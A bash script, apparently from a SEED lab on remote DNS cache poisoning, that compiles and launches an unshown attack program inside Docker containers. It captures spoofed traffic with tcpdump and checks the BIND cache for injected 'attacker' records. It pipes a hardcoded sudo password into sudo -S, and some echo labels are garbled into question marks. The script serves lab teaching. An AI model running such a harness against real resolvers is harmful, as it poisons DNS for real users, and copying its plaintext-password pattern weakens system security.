#!/bin/bash
D="sudo -S"
c() { printf 'dees\n' | $D docker exec "$@" 2>&1; }
cd /home/seed/lab13/remote/volumes || exit 1
gcc -O2 -o attack attack.c || exit 1
echo "build ok"
IFACE=$(ip -br addr | awk '/10\.9\.0\.1\//{print $1; exit}')
echo "IFACE=$IFACE"
c local-dns-server-10.9.0.53 pkill tcpdump 2>/dev/null
printf 'dees\n' | $D docker exec -d local-dns-server-10.9.0.53 tcpdump -i eth0 -n -s0 -w /tmp/c4.pcap 'udp and dst port 33333'
sleep 1
printf 'dees\n' | $D docker exec -d -w /volumes seed-attacker timeout 45 ./attack $IFACE
sleep 5
c local-dns-server-10.9.0.53 pkill -INT tcpdump
sleep 1
echo "--- ???+??"
c local-dns-server-10.9.0.53 tcpdump -r /tmp/c4.pcap -nn 2>&1 | awk '{print $3}' | sort | uniq -c | sort -rn | head -8
echo "=== ??????"
sleep 42
c local-dns-server-10.9.0.53 rndc dumpdb -cache
echo "--- attacker ??"
c local-dns-server-10.9.0.53 grep -c attacker /var/cache/bind/dump.db
c local-dns-server-10.9.0.53 grep -n attacker /var/cache/bind/dump.db | head -3
c seed-attacker pkill -f attack 2>/dev/null
echo "=== DONE"